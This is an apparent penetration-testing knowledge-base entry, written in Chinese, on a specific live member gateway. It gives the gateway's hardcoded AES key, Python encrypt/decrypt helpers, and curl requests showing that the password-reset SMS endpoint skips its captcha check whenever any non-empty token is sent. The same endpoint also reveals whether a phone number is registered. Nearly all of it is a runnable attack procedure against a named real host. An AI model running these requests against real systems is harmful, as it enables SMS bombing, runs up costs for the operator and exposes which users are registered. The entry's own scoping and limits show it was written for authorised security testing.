# rns-client 找回密码短信下发面：易盾 validate 仅判非空 → 免滑块发码 + 手机号注册态枚举

## 适用与前置
- 目标：rns 线会员网关（Spring Cloud Gateway），会员端微服务前缀 `/rns-client/member/*`。本实例 `https://gw.gwpg.cc`（同族另有 `gw.gwpg1.cc` 等同构网关）。只打与主站同后端的网关，不要碰弱关联子站/CDN/第三方。
- 信封（前端 bundle + 多轮实测定型）：`body = base64(AES-128-CBC-PKCS7(JSON明文, key=IV=64xiq4pD8WQPKlG0))`。`token` 头是同 key 的另一段 AES 信封；本链零凭据，可留空。
- 固定头：`Content-Type: application/json`、`M: S2MF`、`Ct: 2`、`x-sys: 1`；可选 `Base: https://<主站域名>/`。服务端会自动补 `clientType=2`。
- **必须 `curl --noproxy '*'` 直连**（走本机/平台代理会 TLS EOF、000 或被改写 → 全阴性假结论）。
- 响应是 AES 密文，必须用同一 key 解密后看 `msg`；**不要只比长度**：`108B` 既可能是「行为验证异常」也可能是「请输入正确的手机号」，同长度撞车。

## 0) 加解密小工具
```python
import json
from base64 import b64encode, b64decode
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

KEY = b"64xiq4pD8WQPKlG0"   # IV == KEY，固定，非随机

def enc(o):
    pt = json.dumps(o, separators=(",", ":")).encode()
    return b64encode(AES.new(KEY, AES.MODE_CBC, KEY).encrypt(pad(pt, 16))).decode()

def dec(b):
    return unpad(AES.new(KEY, AES.MODE_CBC, KEY).decrypt(b64decode(b)), 16).decode()
```

## 1) 阴性对照：先证明门存在
请求（**不带 validate**）：
```bash
BODY=$(python3 - <<'PY'
import json; from base64 import b64encode
from Crypto.Cipher import AES; from Crypto.Util.Padding import pad
K=b"64xiq4pD8WQPKlG0"
o={"mobile":"86 19900000001","imei":"secv-imei-10d7e39fdfbf"}
print(b64encode(AES.new(K,AES.MODE_CBC,K).encrypt(pad(json.dumps(o,separators=(",",":")).encode(),16))).decode())
PY
)
curl -sS --noproxy '*' -X POST 'https://gw.gwpg.cc/rns-client/member/forgetPassword/sendOpt' \
  -H 'Content-Type: application/json' -H 'M: S2MF' -H 'Ct: 2' -H 'x-sys: 1' \
  -H 'Base: https://<主站域名>/' --data "$BODY" -o resp.bin -w '%{http_code} %{size_download}\n'
```
期望：`200 / 108B`，解密 `{"body":null,"msg":"行为验证异常","code":500,"success":false}`。
这条是**前提**：说明服务端确实挂了易盾门。

## 2) 关键阳性：随机 validate 直接越过
同一条请求，body 改为：
```json
{"mobile":"86 19900000001","validate":"<本地 os.urandom(20).hex() 生成的 40 位 hex>","imei":"secv-imei-10d7e39fdfbf"}
```
`validate` 必须是**从未向** `/rns-auth/auth/behavior/verify/dun` 换取过的本地随机值（等价于任意非空字符串）。
期望：`200 / 128B`，解密 `{"body":null,"msg":"手机号未注册，请重新输入","code":500,"success":false}`。

**判据（缺一不可）**：同一接口同时存在「行为验证异常」与业务层「手机号未注册」两档响应；文案从校验门跳到查库分支 ⇒ 人机验证被绕过。
若手上有一个已注册手机号（自建号），把 mobile 换成它，应看到不同分支（进入发码/成功文案），据此确认这是**注册态二态预言机**。**只用自己的号做基线，不要批量枚举真实用户号码。**

## 3) 交叉对照：证明是分支差异而非全站策略
把同一随机 40 位 hex 作为 `verifyId` 打注册链：
```
POST /rns-client/member/usernameRegister
```
期望：`{"body":null,"msg":"行为验证码验证失败","code":4011}`。
即：注册/登录链真实校验易盾签发态，找回链只判非空 → 修复点应落在 sendOpt 自己的校验分支。

## 4) 影响面收口（必须做，避免夸大）
| 面 | 请求 | 期望回显 | 结论 |
|---|---|---|---|
| 重置提交 | `POST /rns-client/member/forgetPassword` body `{"mobile","validateCode":"0000","password","rePassword"}` | `{"msg":"请输入正确的验证码","code":500}` | 4 位短信码仍是唯一实质校验，**不构成账号接管** |
| 登录态找回 | `POST /rns-client/member/findLoginPwd/sentOpt` body `{imei:...}` | `{"msg":"您的登录状态已失效","code":5004}` | 鉴权前置，此路不通 |
| 支付密码 | `POST /rns-client/balance/updatePayPassword/sentOpt` body `{imei:...}` | 同上 `5004` | 提现控制面不由此路突破 |
| 空 body | 任意上述端点 body 为空 | `400 {"msg":"设备ID必填"}` | 参数层基线，别误判为漏洞 |

## 5) 危害（诚实口径）
成立：① 唯一人机防线（网易易盾 jigsaw/行为验证）在**找回密码短信下发**这一条分支上失效 → 零凭据、免滑块的短信下发入口（短信轰炸 / 通道费用消耗）；② 附带的手机号注册态预言机（零 token，可为任意号码判定是否已注册）。
不成立（已实测证伪）：重置口令（4 位短信码挡着）、支付密码重置、提现/资金面 —— 均鉴权前置或另有校验。

## 常见失败原因
- 走代理：`000` / TLS EOF / 空体，全部结论作废 → 一律 `--noproxy '*'`。
- IV 用随机值：解密乱码；本族 **IV 必须等于 key**。
- 漏 `M/Ct/x-sys` 头：网关直接 4xx 或路由不到，看起来像接口不存在。
- `validate` 传空串或不传：只会命中「行为验证异常」，误以为门很严；必须传非空（40 hex 或任意非空串）。
- 拿 `usernameRegister` 试同一招得 `4011` 就以为失败：那是**注册链**，本条只在 sendOpt 分支成立。
- 串行 ≥3s，勿并发：该网关有网关级限速/风控，突发会污染样本。

## 关联
- kb#929（negative/sqly）：同一端点的 `mobile/imei` SQL 注入已证否（格式白名单前置拦截），但该条已记录本端点为「唯一先查库再分支」的零凭据 handler 及「手机号未注册」常量密文口径，可作信封与解密基线的复用参考。本条与其不重复：突破点是**人机校验只判非空**，不是注入。